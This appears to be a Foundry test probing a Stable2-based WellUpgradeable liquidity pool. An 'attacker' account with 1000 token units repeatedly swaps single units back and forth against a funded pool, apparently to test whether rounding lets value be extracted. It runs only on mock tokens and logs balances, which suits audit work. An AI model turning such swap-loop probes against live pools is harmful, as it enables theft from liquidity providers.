// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import {IERC20} from "oz/token/ERC20/IERC20.sol";
import {ERC1967Proxy} from "oz/proxy/ERC1967/ERC1967Proxy.sol";
import {Aquifer} from "src/Aquifer.sol";
import {WellUpgradeable} from "src/WellUpgradeable.sol";
import {Stable2} from "src/functions/Stable2.sol";
import {Stable2LUT1} from "src/functions/StableLUT/Stable2LUT1.sol";
import {Call} from "src/interfaces/IWell.sol";
import {LibWellUpgradeableConstructor} from "src/libraries/LibWellUpgradeableConstructor.sol";
import {MockToken} from "mocks/tokens/MockToken.sol";
contract Probe6 is Test {
    function test_six() public {
        IERC20[] memory tokens = new IERC20[](2);
        tokens[0] = IERC20(address(new MockToken("A", "A", 6)));
        tokens[1] = IERC20(address(new MockToken("B", "B", 6)));
        Aquifer aquifer = new Aquifer();
        Call memory wf = Call(address(new Stable2(address(new Stable2LUT1()))), abi.encode(6, 6));
        (bytes memory imm, bytes memory ini) = LibWellUpgradeableConstructor.encodeWellDeploymentData(address(aquifer), tokens, wf, new Call[](0));
        address bored = aquifer.boreWell(address(new WellUpgradeable()), imm, ini, bytes32(0));
        WellUpgradeable well = WellUpgradeable(address(new ERC1967Proxy(bored, LibWellUpgradeableConstructor.encodeWellInitFunctionCall(tokens, wf))));
        address lp = makeAddr("lp"); address attacker = makeAddr("attacker");
        MockToken(address(tokens[0])).mint(lp, 1_000_000e6);
        MockToken(address(tokens[1])).mint(lp, 1_300_000e6);
        MockToken(address(tokens[0])).mint(attacker, 1000);
        vm.startPrank(lp);
        tokens[0].approve(address(well), type(uint256).max); tokens[1].approve(address(well), type(uint256).max);
        uint256[] memory amts = new uint256[](2); amts[0] = 1_000_000e6; amts[1] = 1_300_000e6;
        well.addLiquidity(amts, 0, lp, type(uint256).max);
        vm.stopPrank();
        vm.startPrank(attacker);
        tokens[0].approve(address(well), type(uint256).max); tokens[1].approve(address(well), type(uint256).max);
        for (uint256 k; k < 50; k++) {
            try well.swapFrom(tokens[0], tokens[1], 1, 0, attacker, type(uint256).max) {} catch {}
            uint256 b1 = tokens[1].balanceOf(attacker);
            if (b1 > 0) try well.swapFrom(tokens[1], tokens[0], b1, 0, attacker, type(uint256).max) {} catch {}
        }
        vm.stopPrank();
        emit log_named_uint("bal0", tokens[0].balanceOf(attacker));
        emit log_named_uint("bal1", tokens[1].balanceOf(attacker));
    }
}
